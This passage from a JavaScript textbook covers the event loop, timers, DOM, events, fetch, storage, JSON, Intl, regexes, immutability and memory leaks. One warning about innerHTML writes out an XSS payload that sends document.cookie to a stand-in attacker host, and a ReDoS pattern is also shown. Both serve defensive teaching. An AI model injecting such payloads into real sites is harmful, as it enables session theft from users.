2. The microtask queue now holds, in order: `micro 1`, `micro 3`, and the continuation after `await null`. They run in that order. `micro 1` adds `micro 2` to the **end** of the microtask queue, and it runs before any timer, because the microtask queue is emptied completely.
3. Only then do the timers run, in the order they were scheduled.

### Long tasks freeze the page

Because rendering happens **between** tasks, a task that runs for 500 ms blocks every frame for 500 ms: clicks are ignored, animations stop and the page feels broken. Browsers call any task longer than 50 ms a **long task**, and it directly hurts the Core Web Vital **INP** (Interaction to Next Paint).

```javascript
// ❌ Blocks rendering for the whole loop
function processAll(points) {
  for (const p of points) heavyCalculation(p);
}

// ✅ Process in chunks and yield to the browser between chunks
async function processInChunks(points, chunkSize = 500) {
  for (let i = 0; i < points.length; i += chunkSize) {
    for (const p of points.slice(i, i + chunkSize)) heavyCalculation(p);
    await new Promise((r) => setTimeout(r, 0));   // a new task: lets the browser render
  }
}
```

For truly heavy work (parsing a large file, image processing, running a model), move it off the main thread into a **Web Worker**:

```javascript
// main.js
const worker = new Worker(new URL("./route-worker.js", import.meta.url), { type: "module" });
worker.postMessage(rawGpsPoints);                       // data is copied to the worker
worker.onmessage = (e) => drawRoute(e.data);            // result comes back as a message

// route-worker.js: runs on another thread; no DOM access here
self.onmessage = (e) => {
  const simplified = simplifyRoute(e.data);             // heavy CPU work
  self.postMessage(simplified);
};
```

> **Difference:** **microtask vs macrotask (task).** Microtasks (promise callbacks, `await` continuations, `queueMicrotask`) run immediately after the current task, all of them, before rendering. Macrotasks (`setTimeout`, events, network callbacks) run one per loop turn, with a chance to render in between. Yielding with `await Promise.resolve()` does **not** let the browser paint; yielding with `setTimeout` (a new task) does.

> **In one line:** The browser runs one task, then all microtasks, then possibly renders a frame, so long tasks freeze the page and heavy work belongs in chunks or a Web Worker.

> **Looking ahead:** In March 2024 Google replaced First Input Delay with **INP** as a Core Web Vital, which means a page is now judged on how quickly it responds to every interaction, not just the first. Chrome has also shipped `scheduler.yield()`, a simple way for a long function to pause, let the browser handle input and paint, and then continue. Expect performance advice and frameworks to focus more on breaking work into small pieces, and expect `scheduler.yield()` style APIs to spread to other browsers. What to learn now: the task and microtask model in this section, and how to read the Performance panel in DevTools, because spotting a long task is the first step to fixing a slow interaction.

## 14.21 Timers, debounce and throttle

### `setTimeout`, `setInterval` and `requestAnimationFrame`

```javascript
const id = setTimeout(() => console.log("once, after at least 1 s"), 1000);
clearTimeout(id);                       // cancel before it runs

const tick = setInterval(() => console.log("every 5 s"), 5000);
clearInterval(tick);                    // always clear intervals you start
```

A delay is a **minimum**, never a guarantee. The callback runs only when the event loop reaches it, after the current task and all microtasks. Browsers also clamp deeply nested timers to at least about 4 ms, and **throttle timers in background tabs** to about once per second or less, to save battery.

> **Common mistake:** Using `setInterval` to drive animation or a countdown and assuming it fires exactly on time. Delays accumulate, and in a background tab the interval nearly stops. For animation use `requestAnimationFrame`. For a countdown, store the **end time** and compute the remaining time from `Date.now()` on every tick, so the display corrects itself.

```javascript
// Smooth animation tied to the screen's refresh rate; pauses in background tabs
function animateMarker(marker, from, to, durationMs) {
  const start = performance.now();
  function frame(now) {
    const t = Math.min((now - start) / durationMs, 1);   // progress 0 → 1
    marker.setPosition({
      lat: from.lat + (to.lat - from.lat) * t,
      lng: from.lng + (to.lng - from.lng) * t,
    });
    if (t < 1) requestAnimationFrame(frame);
  }
  requestAnimationFrame(frame);
}
```

### Debounce: wait until the user stops

**Debouncing** delays a function until a burst of calls has stopped for a given time. A search box should call the API once the user pauses typing, not on every keystroke.

```javascript
function debounce(fn, waitMs) {
  let timer;                                      // shared by every call: a closure
  return (...args) => {
    clearTimeout(timer);                          // cancel the previous pending call
    timer = setTimeout(() => fn(...args), waitMs);
  };
}

const searchMedicine = debounce((q) => console.log("API call for", q), 300);
searchMedicine("p");
searchMedicine("pan");
searchMedicine("panadol");   // only this one runs, 300 ms after the last keystroke
```

### Throttle: at most once per interval

**Throttling** lets a function run at most once per time window, however often it is called.

```javascript
function throttle(fn, intervalMs) {
  let last = 0;
  return (...args) => {
    const now = Date.now();
    if (now - last >= intervalMs) {
      last = now;
      fn(...args);
    }
  };
}

// NOX: the phone's GPS may report several times per second;
// send at most one update every 5 seconds over Socket.IO
const sendLocation = throttle((pos) => socket.emit("location:update", pos), 5000);
// navigator.geolocation.watchPosition((p) => sendLocation({ lat: p.coords.latitude, ... }));
```

> **Difference:** **debounce vs throttle.** **Debounce** waits for silence: it runs once, after the calls stop (search-as-you-type, saving a draft, resize end). **Throttle** runs regularly during the burst, at most once per interval (scroll position, GPS updates, mouse-move tracking). If the user types for ten seconds without stopping, a 300 ms debounce runs once at the end; a 300 ms throttle runs about 33 times.

> **Real-world example:** In NOX, throttling GPS updates to one every few seconds on the phone cuts server load and mobile data use dramatically, while the dashboard smooths the gaps by animating markers between positions with `requestAnimationFrame`. Chapter 25 (Real-Time Systems with WebSockets and Socket.IO) builds this end to end.

> **In one line:** Timer delays are minimums, `requestAnimationFrame` is for animation, debounce runs after the calls stop, and throttle runs at most once per interval.

## 14.22 The DOM API

> **The problem it solved:** Early JavaScript could do little more than validate forms and swap images, and Netscape and Internet Explorer each exposed the page to scripts in their own incompatible way. Developers wrote every feature twice. The W3C standardised the **Document Object Model (DOM)** from 1998 onwards: one tree of objects representing the page, with the same methods in every browser. Inconsistencies remained for years, which is why **jQuery** (2006) became hugely popular as a compatibility layer. Modern browsers now implement the DOM consistently, so the native API is enough for most work, and frameworks such as React build on top of it.

The **DOM** is the browser's live, in-memory tree of objects built from your HTML (Chapter 11, HTML). JavaScript reads and changes the page by working with this tree; the browser re-renders whatever changed.

### Selecting elements

```javascript
const form = document.querySelector("#search-form");          // first match or null
const cards = document.querySelectorAll(".donor-card");       // static NodeList of all matches
const input = form.querySelector("input[name='q']");          // search inside an element
const list = document.getElementById("results");              // fastest for ids

for (const card of cards) console.log(card.dataset.id);       // NodeList is iterable
```

### Creating and changing content safely

```javascript
function renderDonor(donor) {
  const li = document.createElement("li");
  li.className = "donor-card";
  li.dataset.id = donor.id;                         // becomes data-id="..."

  const name = document.createElement("strong");
  name.textContent = donor.name;                    // text only: HTML is NOT interpreted

  const meta = document.createElement("span");
  meta.textContent = ` ${donor.group} · ${donor.km} km`;

  li.append(name, meta);                            // append several nodes at once
  return li;
}

const fragment = document.createDocumentFragment();  // build off-screen, insert once
for (const d of donors) fragment.append(renderDonor(d));
list.replaceChildren(fragment);                      // clear the list and insert in one step
```

| Method / property | Does |
|---|---|
| `el.textContent = s` | Set plain text (safe) |
| `el.innerHTML = s` | Parse `s` as HTML (dangerous with user data) |
| `el.append(...)` / `el.prepend(...)` | Add children at the end / start |
| `el.before(...)` / `el.after(...)` | Insert siblings |
| `el.remove()` | Remove the element |
| `el.replaceChildren(...)` | Replace all children |
| `el.classList.add/remove/toggle/contains` | Manage classes |
| `el.setAttribute(name, v)` / `el.getAttribute(name)` | Attributes |
| `el.dataset.key` | `data-key` attributes |
| `el.style.setProperty("--x", "4px")` | Inline styles and CSS variables |
| `el.closest(selector)` | Nearest ancestor (or itself) matching a selector |

> **Warning:** Never put untrusted text into `innerHTML`. If a donor's name is `<img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">` and you write `li.innerHTML = donor.name`, that code runs in your users' browsers. This is **cross-site scripting (XSS)**, one of the most common web vulnerabilities (Chapter 9). Use `textContent` for text. React escapes text by default for the same reason; its `dangerouslySetInnerHTML` is named to warn you.

### Layout thrashing

Reading a layout value (`offsetHeight`, `getBoundingClientRect()`) forces the browser to calculate layout immediately if styles have changed. Alternating writes and reads in a loop forces a full layout each time.

```javascript
// ❌ Read, write, read, write: one forced layout per element
for (const el of items) el.style.height = `${el.offsetWidth / 2}px`;

// ✅ Read everything first, then write everything
const widths = [...items].map((el) => el.offsetWidth);
items.forEach((el, i) => { el.style.height = `${widths[i] / 2}px`; });
```

> **Difference:** **`textContent` vs `innerText` vs `innerHTML`.** `textContent` gets or sets the raw text of an element and its children, fast and safe. `innerText` returns text as it is **rendered** (it respects CSS such as `display: none`), which forces a layout calculation and is slower. `innerHTML` gets or sets HTML markup, parsing strings as HTML, which is powerful but an XSS risk with user data.

> **In one line:** The DOM is a live tree you query with `querySelector` and change with `createElement`, `textContent` and `append`, while avoiding `innerHTML` for user data and batching layout reads before writes.

> **From the past:** In the mid-2000s every browser had its own DOM quirks. Internet Explorer used `attachEvent` while other browsers used `addEventListener`, and simple tasks such as finding elements by class needed different code per browser. In 2006 **John Resig** released **jQuery**, which hid these differences behind one short API such as `$(".card").hide()`. It became the most used JavaScript library on the web for years. Then the standard DOM caught up: `querySelector`, `classList`, `fetch` and consistent events arrived in every browser. In 2018 GitHub wrote publicly about removing jQuery from its front end, and Bootstrap 5 (2021) dropped it too. The lesson: libraries often exist to fill gaps in the platform, and once the platform fills the gap, plain DOM code like the code in this section is the better choice.

## 14.23 Events: bubbling, capturing and delegation

### Listening for events

```javascript
const button = document.querySelector("#locate");

function onClick(event) {
  console.log(event.type);           // "click"
  console.log(event.target);         // the element actually clicked (maybe a child icon)
  console.log(event.currentTarget);  // the element this listener is attached to (button)
}

button.addEventListener("click", onClick);
button.removeEventListener("click", onClick);       // must pass the SAME function

button.addEventListener("click", onClick, { once: true });          // auto-removed after once
window.addEventListener("scroll", onScroll, { passive: true });  // will not preventDefault
```

### The three phases

When you click an element, the event does not go only to that element. It travels through the tree in three phases.

```text
   window
     │  1. CAPTURE phase: from the top down to the target
     ▼     (listeners with { capture: true } run here)
   document
     │
   <ul id="results">
     │
   <li class="donor-card">
     │
   <button>Request</button>  ← 2. TARGET phase: the clicked element
     │
     ▲  3. BUBBLE phase: back up from the target to the top
     │     (normal listeners run here, on each ancestor)
```

```javascript
ul.addEventListener("click", () => console.log("ul (bubble)"));
ul.addEventListener("click", () => console.log("ul (capture)"), { capture: true });
button.addEventListener("click", () => console.log("button"));
// Clicking the button logs: "ul (capture)", "button", "ul (bubble)"
```

| Method | Effect |
|---|---|
| `event.preventDefault()` | Stop the browser's **default action** (submitting a form, following a link, checking a box) |
| `event.stopPropagation()` | Stop the event travelling to further elements in the tree |
| `event.stopImmediatePropagation()` | Also stop other listeners on the same element |

> **Difference:** **`preventDefault` vs `stopPropagation`.** `preventDefault()` cancels what the **browser** would do by default, such as navigating when a link is clicked or reloading the page when a form is submitted; the event still bubbles. `stopPropagation()` stops **other elements' listeners** from hearing the event; the default action still happens. They are independent, and you often need only `preventDefault`.

### Event delegation

Instead of adding a listener to every one of 500 donor cards, add **one** listener to their parent and use bubbling to find which card was clicked. This also works for cards added later.

```javascript
const results = document.querySelector("#results");

results.addEventListener("click", (event) => {
  // Find the nearest card button from wherever the click landed (an icon, the text...)
  const button = event.target.closest("button[data-action='request']");
  if (!button || !results.contains(button)) return;          // click was elsewhere

  const card = button.closest("[data-id]");
  requestDonation(card.dataset.id);
});
```

> **Key idea:** Event delegation means one listener on a stable parent, `event.target.closest(...)` to find the element you care about, and data attributes to know which item it was. It uses less memory, needs no cleanup when items are re-rendered, and handles items that do not exist yet.

### Removing many listeners at once with `AbortController`

```javascript
const controller = new AbortController();
const { signal } = controller;

window.addEventListener("resize", onResize, { signal });
window.addEventListener("keydown", onKey, { signal });
socketButton.addEventListener("click", onConnect, { signal });

// Later, e.g. when a widget is destroyed: remove all three listeners in one call
controller.abort();
```

### Custom events

```javascript
// Announce something to any part of the page that cares
window.dispatchEvent(new CustomEvent("donor:selected", { detail: { id: 7 } }));
window.addEventListener("donor:selected", (e) => console.log(e.detail.id));
```

> **Note:** React attaches a small number of listeners at the root of your app and dispatches events to your components itself, which is event delegation done for you. Its event object is a cross-browser wrapper with the same `preventDefault()` and `stopPropagation()` methods (Chapter 16).

> **In one line:** Events capture down, hit the target, then bubble up, so one listener on a parent can handle many children through delegation, and an `AbortController` signal removes listeners in bulk.

## 14.24 `fetch` and `AbortController`

> **The problem it solved:** Until the late 1990s, getting new data meant reloading the whole page. Microsoft added an object later standardised as **XMLHttpRequest** to Internet Explorer 5 (1999), letting scripts request data in the background. In 2005, Jesse James Garrett named the technique **Ajax**, and apps such as Gmail and Google Maps showed what it could do. XMLHttpRequest's event-based API was clumsy, so browsers introduced the Promise-based **Fetch API** in the mid-2010s. Node.js added a built-in `fetch` in version 18, so the same code now works on both sides.

### GET and POST with JSON

```javascript
// GET with query parameters built safely
const url = new URL("/pharmacies", "http://localhost:4000");
url.searchParams.set("medicine", "panadol 500mg");     // encoded for you
url.searchParams.set("radiusKm", "5");

const res = await fetch(url, { headers: { Accept: "application/json" } });
if (!res.ok) throw new Error(`HTTP ${res.status}`);    // fetch does NOT throw on 404/500
const pharmacies = await res.json();
```

```javascript
// POST JSON to the NestJS API
async function createRequest(body, token) {
  const res = await fetch("http://localhost:4000/blood-requests", {
    method: "POST",
    headers: {
      "Content-Type": "application/json",          // tell the server the body is JSON
      Authorization: `Bearer ${token}`,
    },
    body: JSON.stringify(body),                     // the body must be a string
  });

  if (!res.ok) {
    const problem = await res.json().catch(() => ({}));   // error body may not be JSON
    throw new Error(problem.message ?? `HTTP ${res.status}`);
  }
  return res.json();
}
```

> **Common mistake:** Expecting `fetch` to reject when the server answers `404` or `500`. `fetch` only rejects for **network failures** (no connection, DNS failure, CORS blocked, aborted). Any HTTP response, including errors, fulfils the promise. You must check `res.ok` (true for status 200 to 299) or `res.status` yourself. Libraries such as Axios throw on error statuses, which is one reason people use them.

### Cancelling and timing out

An **`AbortController`** creates a `signal` that you pass to `fetch`. Calling `abort()` cancels the request, and the `fetch` promise rejects with an `AbortError`.

```javascript
// Search-as-you-type: cancel the previous request when a new one starts,
// so a slow old response can never overwrite newer results
let current;

async function search(q) {
  current?.abort();                         // cancel the request in flight, if any
  current = new AbortController();

  try {
    const res = await fetch(`/api/search?q=${encodeURIComponent(q)}`, {
      signal: AbortSignal.any([current.signal, AbortSignal.timeout(8000)]),  // abort OR 8 s
    });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    return await res.json();
  } catch (err) {
    if (err.name === "AbortError") return null;       // replaced by a newer search: ignore
    if (err.name === "TimeoutError") throw new Error("The server took too long");
    throw err;
  }
}
```

> **Real-world example:** In Pillpoint, a user types "pana", then "panadol". If the request for "pana" is slow and finishes **after** the one for "panadol", the list shows the wrong results. This is a **race condition**. Aborting the old request (as above), or ignoring responses that are not for the latest query, fixes it. Data libraries like TanStack Query handle this for you in React (Chapter 16).

### Cookies, credentials and CORS

By default, `fetch` to a **different origin** (another domain, port or protocol) does not send cookies, and the browser blocks the response unless the server allows it with **CORS** headers (Chapter 2, How the Internet and the Web Work). To send cookies to your NestJS API on another origin, use `credentials: "include"` and configure CORS on the server to allow that exact origin with credentials.

```javascript
await fetch("https://api.bloodbridge.pk/me", { credentials: "include" });
```

> **In one line:** `fetch` returns a promise for a `Response` that you must check with `res.ok`, and an `AbortController` (or `AbortSignal.timeout`) cancels requests to prevent race conditions and hangs.

## 14.25 Browser storage

| Storage | Capacity (typical) | Lifetime | API | Sent to server | Good for |
|---|---|---|---|---|---|
| **Cookies** | about 4 KB each | Until expiry date (or tab session) | `Set-Cookie` header; `document.cookie` | **Yes, with every request** to that site | Session IDs, auth tokens (as `HttpOnly`) |
| **localStorage** | about 5 MB per origin | Forever, until cleared | Synchronous, strings only | No | Preferences: theme, language, recent searches |
| **sessionStorage** | about 5 MB per origin | Until the tab closes | Synchronous, strings only | No | One-tab state: a multi-step form in progress |
| **IndexedDB** | Large (a share of disk space) | Forever, until cleared | Asynchronous, stores structured objects | No | Offline data, caches, large datasets |
| **Cache Storage** | Large | Until cleared | Asynchronous, with Service Workers | No | Offline pages and assets (PWAs) |

### localStorage and sessionStorage

```javascript
// Values are always strings: serialise objects with JSON
const recent = JSON.parse(localStorage.getItem("recentSearches") ?? "[]");
const updated = [query, ...recent.filter((q) => q !== query)].slice(0, 5);
localStorage.setItem("recentSearches", JSON.stringify(updated));

localStorage.removeItem("recentSearches");
sessionStorage.setItem("wizardStep", "2");

// React to changes made in OTHER tabs of the same site
window.addEventListener("storage", (e) => {
  if (e.key === "theme") applyTheme(e.newValue);
});
```

> **Warning:** Do not store access tokens or other secrets in `localStorage`. Any script running on your page, including a compromised npm package or an XSS bug, can read it with one line and send it away. Prefer an **`HttpOnly`, `Secure`, `SameSite`** cookie set by the server, which JavaScript cannot read at all. Chapter 24 (NestJS in Production) builds this flow with access and refresh tokens.

### Cookies

Cookies are usually set by the **server** in a response header:

```text
Set-Cookie: refresh=eyJhbGciOi...; HttpOnly; Secure; SameSite=Lax;
            Path=/auth; Max-Age=604800
```

| Attribute | Meaning |
|---|---|
| `HttpOnly` | JavaScript cannot read it (`document.cookie` hides it): protects against token theft by XSS |
| `Secure` | Sent only over HTTPS |
| `SameSite=Lax` / `Strict` / `None` | Controls whether it is sent on cross-site requests: protects against CSRF |
| `Max-Age` / `Expires` | Lifetime; without them, it is deleted when the browser session ends |
| `Path` / `Domain` | Which URLs receive it |

### IndexedDB

IndexedDB is a real database in the browser: it stores objects (not just strings), has indexes, works asynchronously and holds far more data. Its native API is event-based and verbose, so most developers use a small wrapper such as the `idb` package.

```javascript
// With the idb package: npm install idb
import { openDB } from "idb";

const db = await openDB("nox-offline", 1, {
  upgrade(db) {
    // Runs when the database is created or its version increases
    const store = db.createObjectStore("positions", { keyPath: "id", autoIncrement: true });
    store.createIndex("byDevice", "deviceId");
  },
});

await db.add("positions", { deviceId: "A12", lat: 32.57, lng: 74.08, at: Date.now() });
const forA12 = await db.getAllFromIndex("positions", "byDevice", "A12");
```

> **Difference:** **localStorage vs sessionStorage vs IndexedDB vs cookies.** `localStorage` keeps small strings forever and blocks the main thread while reading. `sessionStorage` is the same but per tab, cleared when the tab closes. IndexedDB stores large structured data asynchronously and is the choice for offline apps. Cookies are tiny and are sent to the server with every request, which makes them right for session and authentication data (as `HttpOnly`) and wrong for anything else.

> **In one line:** Use cookies (`HttpOnly`) for authentication, `localStorage` for small preferences, `sessionStorage` for per-tab state, and IndexedDB for large or offline data.

## 14.26 JSON

**JSON** (JavaScript Object Notation) is a text format for data, based on JavaScript's object and array syntax. It was popularised by Douglas Crockford in the early 2000s and is now the standard format for web APIs.

```javascript
const donor = {
  name: "Ayesha",
  group: "O-",
  lastDonation: new Date("2026-08-01"),
  tags: ["regular"],
};

const text = JSON.stringify(donor);
// '{"name":"Ayesha","group":"O-",
//   "lastDonation":"2026-08-01T00:00:00.000Z","tags":["regular"]}'

const pretty = JSON.stringify(donor, null, 2);           // indented, for logs and files
const back = JSON.parse(text);
console.log(typeof back.lastDonation);                   // "string" ← no longer a Date
```

### What JSON cannot represent

| JavaScript value | After `JSON.stringify` |
|---|---|
| `Date` | ISO string (via its `toJSON` method) |
| `undefined`, functions, symbols (as values in objects) | Property is **removed** |
| `NaN`, `Infinity` | `null` |
| `Map`, `Set` | `{}` (empty object) |
| `BigInt` | **Throws** `TypeError` |
| Circular references | **Throws** `TypeError` |

```javascript
// Reviver: convert date strings back to Date objects while parsing
const revived = JSON.parse(text, (key, value) =>
  key === "lastDonation" ? new Date(value) : value,
);
console.log(revived.lastDonation instanceof Date);   // true

// Replacer and toJSON: control what gets serialised
class User {
  constructor(email, passwordHash) { this.email = email; this.passwordHash = passwordHash; }
  toJSON() { return { email: this.email }; }         // never serialise the hash
}
console.log(JSON.stringify(new User("a@b.pk", "$2b$10...")));   // {"email":"a@b.pk"}
```

> **Common mistake:** Calling `JSON.parse` on data from the network, `localStorage` or a file without a `try`/`catch`. Invalid JSON throws a `SyntaxError` that can crash the page or the server. Wrap it, and then **validate the shape** of the result (for example with a Zod schema, Chapter 15), because valid JSON can still contain the wrong fields.

> **In one line:** JSON turns data into text and back, but dates come back as strings, `undefined` and `Map` disappear, and `BigInt` throws, so revive, convert and validate deliberately.

## 14.27 Dates, time zones and `Intl`

### The `Date` object and its traps

A `Date` stores one number: milliseconds since 1 January 1970 UTC (the Unix epoch). Everything else is a view of that number in some time zone.

```javascript
const now = Date.now();                        // number: ms since the epoch
const d = new Date("2026-11-07T05:30:00Z");    // "Z" means UTC
console.log(d.toISOString());     // "2026-11-07T05:30:00.000Z": store and send this

console.log(new Date(2026, 0, 31).getMonth()); // 0 ← months are 0-based: January is 0
console.log(new Date("2026-11-07").toISOString());   // date-only → parsed as UTC midnight
console.log(new Date("2026-11-07T10:00").getHours()); // date-time without Z → LOCAL time
```

> **Common mistake:** Storing and comparing dates as local-time strings such as `"07/11/2026 10:30"`. They are ambiguous (is it 7 November or 11 July?), lose the time zone, and sort incorrectly. Store instants as UTC: ISO strings in JSON, `timestamptz` in PostgreSQL (Chapter 28), `DateTime` in Prisma. Convert to the user's local time **only when displaying**.

> **Note:** The `Date` API is famously awkward: mutable objects, 0-based months, weak time zone support. The new **`Temporal`** API fixes these problems with separate types for instants, plain dates and zoned date-times. It has started shipping in browsers, but check support before relying on it, or use its polyfill. Until then, libraries such as `date-fns` or `Day.js` help with date maths.

### `Intl`: formatting for people

`Intl` is the built-in internationalisation API. It formats numbers, currencies, dates, lists and relative times correctly for any language and region, and it is available in browsers and Node.js.

```javascript
const price = 1250.5;
const pkr = new Intl.NumberFormat("en-PK", { style: "currency", currency: "PKR" });
console.log(pkr.format(price));                                         // "Rs 1,250.50"

console.log(new Intl.NumberFormat("en-IN").format(12500000));   // "1,25,00,000" (lakhs)
console.log(new Intl.NumberFormat("en", { notation: "compact" }).format(1250000));   // "1.3M"

const at = new Date("2026-11-07T05:30:00Z");
console.log(new Intl.DateTimeFormat("en-PK", {
  dateStyle: "medium", timeStyle: "short", timeZone: "Asia/Karachi",
}).format(at));                                           // "07-Nov-2026, 10:30 am"
console.log(new Intl.DateTimeFormat("ur-PK", {
  dateStyle: "full", timeZone: "Asia/Karachi",
}).format(at));                                                         // the date in Urdu

const rtf = new Intl.RelativeTimeFormat("en", { numeric: "auto" });
console.log(rtf.format(-1, "day"));                                     // "yesterday"
console.log(rtf.format(3, "hour"));                                     // "in 3 hours"

console.log(new Intl.ListFormat("en", { type: "conjunction" }).format(["O-", "A+", "B+"]));
// "O-, A+, and B+"

console.log(new Intl.PluralRules("en").select(1));                      // "one" (vs "other")
```

> **Real-world example:** ScamShield AI shows its verdict in English and Urdu. Instead of hand-writing "2 hours ago" or building Urdu dates with string concatenation, the Next.js admin panel and any web views use `Intl.RelativeTimeFormat` and `Intl.DateTimeFormat` with `"ur-PK"`, which already know Urdu month names, digits and word order. Formatting objects are somewhat expensive to create, so create each formatter once and reuse it.

> **In one line:** Store instants in UTC ISO format, watch out for 0-based months and local-time parsing, and format everything for people with `Intl`.

## 14.28 Regular expressions

A **regular expression** (regex) is a pattern that matches text. JavaScript writes them between slashes, `/pattern/flags`, or with `new RegExp(string, flags)`.

### The essentials

| Syntax | Matches |
|---|---|
| `abc` | The exact characters "abc" |
| `.` | Any character except a newline |
| `\d`, `\w`, `\s` | A digit, a word character (letter, digit, `_`), whitespace |
| `\D`, `\W`, `\S` | The opposites |
| `[abc]`, `[a-z]`, `[^0-9]` | One character from a set, a range, or not in a set |
| `^`, `$` | Start, end of the string (or line with the `m` flag) |
| `*`, `+`, `?` | 0 or more, 1 or more, 0 or 1 |
| `{3}`, `{2,5}` | Exactly 3, between 2 and 5 |
| `(...)` | A capture group |
| `(?<name>...)` | A named capture group |
| `(?:...)` | A group that does not capture |
| `a\|b` | `a` or `b` |
| `(?=...)`, `(?!...)` | Lookahead: followed by / not followed by |
| `\b` | A word boundary |

| Flag | Meaning |
|---|---|
| `g` | Global: find all matches |
| `i` | Case-insensitive |
| `m` | Multiline: `^` and `$` match at line breaks |
| `s` | Dot matches newlines too |
| `u` / `v` | Unicode-aware matching (`v` is the newer, more powerful mode) |
| `y` | Sticky: match only at `lastIndex` |
| `d` | Record match start and end indices |

### Using regexes

```javascript
// Validation: anchor with ^ and $ so the WHOLE string must match
const pkMobile = /^03\d{9}$/;                 // 03 followed by 9 digits: 03001234567
const cnic = /^\d{5}-\d{7}-\d$/;              // 35202-1234567-1
console.log(pkMobile.test("03001234567"));    // true
console.log(cnic.test("35202-1234567-1"));    // true

// Extraction: find every link in a suspicious SMS (ScamShield AI)
const sms = "Your parcel is held. Pay at http://bit.ly/x1 or https://evil.pk/login now";
const links = sms.match(/https?:\/\/[^\s]+/gi);
console.log(links);                           // ["http://bit.ly/x1", "https://evil.pk/login"]

// Named groups and replace
const iso = "2026-11-07";
const isoDate = /(?<y>\d{4})-(?<m>\d{2})-(?<d>\d{2})/;
console.log(iso.replace(isoDate, "$<d>/$<m>/$<y>"));   // "07/11/2026"

// matchAll: every match with its groups
for (const m of "A+:3, O-:7".matchAll(/(?<group>[ABO]{1,2}[+-]):(?<count>\d+)/g)) {
  console.log(m.groups.group, Number(m.groups.count));
}

// Build a regex from user input safely (ES2025)
const term = "1.5+2";
const safe = new RegExp(RegExp.escape(term), "i");   // escapes . and + so they match literally
```

> **Warning:** Some patterns take exponential time on certain inputs, a problem called **catastrophic backtracking**. A pattern like `/^(a+)+$/` tested against `"aaaaaaaaaaaaaaaaaaaaaaaaaaaa!"` can freeze a Node.js server for seconds or minutes, and because Node runs your code on one thread, every other request waits. This is a real denial-of-service attack called **ReDoS**. Avoid nested quantifiers such as `(a+)+` or `(a|aa)*`, limit input length before matching, and never build regexes from raw user input without `RegExp.escape`.

> **Tip:** Regexes are excellent for checking formats (phone numbers, IDs, dates) and for extracting simple tokens. They are poor at parsing nested structures such as HTML, and email validation by regex is never perfect. For forms, combine a simple pattern with real verification, such as sending a confirmation code.

> **In one line:** Regexes match text patterns with characters, classes, quantifiers and groups; anchor validation patterns with `^` and `$`, and avoid nested quantifiers that open you to ReDoS.

> **From the past:** On 2 July 2019 **Cloudflare**, which sits in front of millions of websites, suffered a global outage. Engineers had deployed a new rule for their web application firewall, and the rule contained a regular expression that backtracked catastrophically. CPU usage on servers around the world jumped to 100%, and sites behind Cloudflare returned errors until the rule was turned off. Cloudflare's public write-up explained that the new rule had been rolled out everywhere at once, so there was no gradual rollout to catch the problem. The lesson for you: a single regex can take down a whole system, so test patterns against long, hostile inputs and roll out changes gradually.

## 14.29 Immutability patterns

**Immutability** means not changing data in place, but creating a new version with the change. JavaScript does not enforce it, but React, Redux, Riverpod-style thinking and most modern code rely on it, because detecting a change becomes a cheap reference comparison (Chapter 1).

```javascript
const state = {
  filters: { group: "O-", radiusKm: 10 },
  donors: [{ id: 1, name: "Ayesha", available: true }],
};

// Update a nested field: copy each level you change
const next = {
  ...state,
  filters: { ...state.filters, radiusKm: 5 },
};

// Add, remove and update items in an array
const added = [...state.donors, { id: 2, name: "Sana", available: true }];
const removed = state.donors.filter((d) => d.id !== 1);
const toggled = state.donors.map((d) =>
  d.id === 1 ? { ...d, available: !d.available } : d,   // new object only for the changed one
);

console.log(state.filters.radiusKm);   // 10: the original is untouched
console.log(next.donors === state.donors);   // true: unchanged parts are shared, not copied
```

| Goal | Mutating (avoid on shared data) | Immutable |
|---|---|---|
| Add to end | `arr.push(x)` | `[...arr, x]` |
| Remove | `arr.splice(i, 1)` | `arr.filter((_, j) => j !== i)` or `arr.toSpliced(i, 1)` |
| Replace item | `arr[i] = x` | `arr.with(i, x)` or `arr.map(...)` |
| Sort | `arr.sort(fn)` | `arr.toSorted(fn)` |
| Set field | `obj.a = 1` | `{ ...obj, a: 1 }` |
| Remove field | `delete obj.a` | `const { a, ...rest } = obj` |

> **Tip:** Deeply nested updates with spread become hard to read. The **Immer** library lets you write code that looks like mutation (`draft.filters.radiusKm = 5`) inside a function, and produces a correctly copied new object. Redux Toolkit uses Immer internally.

> **Difference:** **`Object.freeze` vs immutable updates.** `Object.freeze` makes one object read-only at runtime, but only one level deep, and it does not help you create the next version. Immutable updates are a coding discipline: you never change existing objects, you create new ones that share unchanged parts. Most codebases use the discipline (often with TypeScript's `readonly` types) and freeze only constants.

> **In one line:** Update data by copying each level you change and sharing the rest, so changes can be detected by comparing references.

> **Looking ahead:** Many frameworks have converged on **signals** for reactive state: Solid, Preact, Vue, Angular and Svelte all use the idea in some form. A signal holds a value, remembers who read it and notifies only those readers when it changes, so the UI updates without comparing whole objects. A TC39 proposal to add signals to JavaScript itself is at an early stage, backed by authors of several of these frameworks. Expect signals to become more common even if the proposal changes shape or takes years. What to learn now: the reference-based immutability in this section and the closures from section 14.6, because both explain how signals and React state detect change.

## 14.30 Memory and performance

### How garbage collection works

JavaScript engines free memory automatically with a **garbage collector** (GC). V8 uses a **mark-and-sweep** approach: starting from **roots** (global variables, the current call stack, active closures), it marks every object it can reach by following references, then frees everything it did not mark. It is also **generational**: most objects die young, so new objects live in a small, frequently cleaned area, and only survivors move to the larger old area that is cleaned less often.

```text
  Roots: globals, call stack, active closures
     │
     ├──► donorsCache (Map) ──► donor objects   ✔ reachable: kept
     │
     └──► activeSocket ──► listeners ──► closures ──► big arrays   ✔ kept
                                                    (even if never used again!)

  objects no path reaches                         ✘ freed
```

### Common leaks in your stack

| Leak | Why it leaks | Fix |
|---|---|---|
| Listeners never removed (`window`, `socket.on`) | The listener's closure, and everything it references, stays reachable | `removeEventListener`, `socket.off`, `AbortController`, cleanup in `useEffect` |
| `setInterval` never cleared | The interval keeps its callback and closure alive forever | `clearInterval` on cleanup |
| Ever-growing caches (`Map` in a module) | Entries are never removed | Size limit (LRU), TTL, or `WeakMap` |
| Detached DOM nodes | Removed from the page but still referenced in a variable or array | Drop references, use `WeakMap`/`WeakRef` for metadata |
| Closures capturing large data | A small callback keeps a huge array alive | Capture only what you need |

```javascript
// React-style cleanup: everything you start, you stop
function startTracking(socket, map) {
  const onPosition = (pos) => map.moveMarker(pos);
  socket.on("location:update", onPosition);
  const poll = setInterval(() => socket.emit("ping"), 25_000);

  return function stop() {               // the caller runs this when the screen closes
    socket.off("location:update", onPosition);
    clearInterval(poll);
  };
}
```

